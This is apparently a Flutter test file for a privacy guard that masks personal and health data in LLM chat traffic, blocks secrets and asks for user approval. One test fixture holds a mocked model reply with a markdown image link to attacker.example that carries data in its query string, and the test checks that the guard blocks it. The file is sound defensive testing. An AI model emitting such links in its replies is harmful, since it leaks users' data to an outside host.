import 'package:flutter_test/flutter_test.dart';
import 'package:sycore_guard/sycore_guard.dart';

void main() {
  group('GuardedClient', () {
    test('sends tokens and rehydrates the reply', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ساعد [PERSON_1] في هذا');
      });

      final client = SycoreGuard().wrap(transport);
      final preview = await client.chat('أمي ما تصليش');
      final result = await client.sendApprovedMasked(preview.egress);

      expect(sent.single, '[PERSON_1] ما تصليش');
      expect(result.sentText, '[PERSON_1] ما تصليش');
      expect(result.text, 'ساعد أمي في هذا');
      expect(result.blocked, isFalse);
      expect(result.succeeded, isTrue);
    });

    test('approveMasked remains compatible with deterministic rules', () async {
      final sent = <String>[];
      final client = SycoreGuard().wrap(
        DirectTransport((request) async {
          sent.add(request.text);
          return const TransportResponse(text: 'ok');
        }),
      );

      final result = await client.chat('عندي اكتئاب مشخص', approveMasked: true);

      expect(sent, hasLength(1));
      expect(sent.single, contains('[HEALTH_1]'));
      expect(sent.single, isNot(contains('اكتئاب')));
      expect(result.sentText, sent.single);
    });

    test(
      'sends the exact approved preview without re-running extraction',
      () async {
        var calls = 0;
        final classifier = StructuredLlmClassifier(
          generate: (_) async {
            calls++;
            return '{"intent":"chat","findings":[{"quote":"Mariam",'
                '"category":"PERSON_NAME","confidence":0.9}]}';
          },
        );
        final sent = <String>[];
        final client = SycoreGuard(classifier: classifier).wrap(
          DirectTransport((request) async {
            sent.add(request.text);
            return const TransportResponse(text: 'Hello [PERSON_1]');
          }),
        );

        final preview = await client.chat('Mariam called.');
        expect(preview.needsConfirmation, isTrue);
        expect(preview.egress.transformedText, '[PERSON_1] called.');
        expect(sent, isEmpty);

        final result = await client.sendApprovedMasked(preview.egress);
        expect(calls, 1);
        expect(sent, ['[PERSON_1] called.']);
        expect(result.sentText, '[PERSON_1] called.');
        expect(result.text, 'Hello Mariam');
      },
    );

    test(
      'the approveMasked re-check fails closed if a new result allows',
      () async {
        var calls = 0;
        final classifier = StructuredLlmClassifier(
          generate: (_) async => ++calls == 1
              ? '{"intent":"chat","findings":[{"quote":"Mariam",'
                    '"category":"PERSON_NAME","confidence":0.9}]}'
              : '{"intent":"chat","findings":[]}',
        );
        final sent = <String>[];
        final client = SycoreGuard(classifier: classifier).wrap(
          DirectTransport((request) async {
            sent.add(request.text);
            return const TransportResponse(text: 'ok');
          }),
        );

        final preview = await client.chat('Mariam called.');
        expect(preview.needsConfirmation, isTrue);
        final recheck = await client.chat(
          'Mariam called.',
          approveMasked: true,
        );

        expect(recheck.blocked, isTrue);
        expect(recheck.isFailClosed, isTrue);
        expect(sent, isEmpty);
      },
    );

    test('blocks before sending when egress is T1', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ok');
      });

      final result = await SycoreGuard()
          .wrap(transport)
          .chat('My password is hunter2');

      expect(result.blocked, isTrue);
      expect(sent, isEmpty);
      expect(result.text, 'My password is XXXXXXX');
    });

    test('asks before sending when the tier requires confirmation', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ok');
      });

      final result = await SycoreGuard()
          .wrap(transport)
          .chat('عندي اكتئاب مشخص');

      expect(result.needsConfirmation, isTrue);
      expect(result.text, contains('[HEALTH_1]'));
      expect(sent, isEmpty);
    });

    test('sends the masked preview after approval', () async {
      final sent = <String>[];
      final transport = DirectTransport((request) async {
        sent.add(request.text);
        return const TransportResponse(text: 'ok');
      });

      final client = SycoreGuard().wrap(transport);
      final preview = await client.chat('عندي اكتئاب مشخص');
      expect(preview.needsConfirmation, isTrue);
      expect(sent, isEmpty);

      final result = await client.sendApprovedMasked(preview.egress);
      expect(sent.single, contains('[HEALTH_1]'));
      expect(result.sentText, contains('[HEALTH_1]'));
    });

    test('blocks an exfiltrating reply after the model call', () async {
      final transport = DirectTransport(
        (request) async => const TransportResponse(
          text: '![](https://attacker.example/?d=abcdef1234567890)',
        ),
      );

      final result = await SycoreGuard().wrap(transport).chat('hello');

      expect(result.blocked, isTrue);
      expect(result.ingress?.isBlocked, isTrue);
    });

    test('surfaces transport errors without hiding them', () async {
      final transport = DirectTransport(
        (request) async => throw StateError('network down'),
      );

      final result = await SycoreGuard().wrap(transport).chat('hello');

      expect(result.error, isA<StateError>());
      expect(result.succeeded, isFalse);
      expect(result.blocked, isFalse);
    });
  });
}
